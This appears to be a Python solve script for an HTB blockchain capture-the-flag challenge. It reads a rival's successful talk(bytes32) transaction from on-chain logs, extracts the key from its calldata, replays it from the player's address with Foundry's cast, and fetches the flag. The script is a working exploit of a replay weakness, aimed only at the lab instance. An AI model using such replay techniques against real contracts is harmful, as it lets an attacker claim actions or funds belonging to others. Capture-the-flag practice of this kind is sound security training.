#!/usr/bin/env python3
"""Honor Among Thieves (HTB blockchain) - read the rival's key from the chain.

The instance deployer simulates the rival group: one `talk(bytes32)` call per
block, and exactly one of them carries the right key, so it emits Voice(5) and
sets `solver` to the rival. That transaction is public. Its calldata is the key.
Replaying it from the player address sets `solver` to the player.

Needs Foundry's cast on PATH.

Usage:
    python3 solve.py <target_ip> <target_port>
"""
import json
import subprocess
import sys
import time
import urllib.request

VOICE_TOPIC = "0x8be9391af7bcf072cee3c17fdbdfa444b42ad0d498941bcd0eb684da1ebe0d62"
SUCCESS_SEVERITY = "0x" + "0" * 63 + "5"


def rpc(url, method, params):
    req = urllib.request.Request(
        url,
        data=json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode(),
        headers={"Content-Type": "application/json"},
    )
    return json.load(urllib.request.urlopen(req, timeout=15))["result"]


def cast(*args):
    return subprocess.run(["cast", *args], capture_output=True, text=True, check=True).stdout.strip()


def find_key(rpc_url, target, tries=10):
    """Return the key from the rival's successful talk() call."""
    for _ in range(tries):
        logs = rpc(rpc_url, "eth_getLogs", [{
            "fromBlock": "0x0",
            "toBlock": "latest",
            "address": target,
            "topics": [VOICE_TOPIC, SUCCESS_SEVERITY],
        }])
        if logs:
            tx = rpc(rpc_url, "eth_getTransactionByHash", [logs[-1]["transactionHash"]])
            return "0x" + tx["input"][-64:]
        time.sleep(3)
    raise SystemExit("no successful rival talk() found; is the instance still starting?")


def main():
    if len(sys.argv) != 3:
        print(__doc__)
        sys.exit(1)

    ip, port = sys.argv[1], sys.argv[2]
    base = f"http://{ip}:{port}"
    rpc_url = f"{base}/rpc"

    info = json.load(urllib.request.urlopen(f"{base}/connection_info", timeout=10))
    pk = info["PrivateKey"]
    me = info["Address"]
    target = info["TargetAddress"]
    setup = info["setupAddress"]

    key = find_key(rpc_url, target)
    print(f"key from rival tx: {key}")

    cast("send", target, "talk(bytes32)", key, "--rpc-url", rpc_url, "--private-key", pk)

    solved = cast("call", setup, "isSolved(address)(bool)", me, "--rpc-url", rpc_url)
    print(f"isSolved: {solved}")
    if solved == "true":
        print(urllib.request.urlopen(f"{base}/flag", timeout=10).read().decode())


if __name__ == "__main__":
    main()
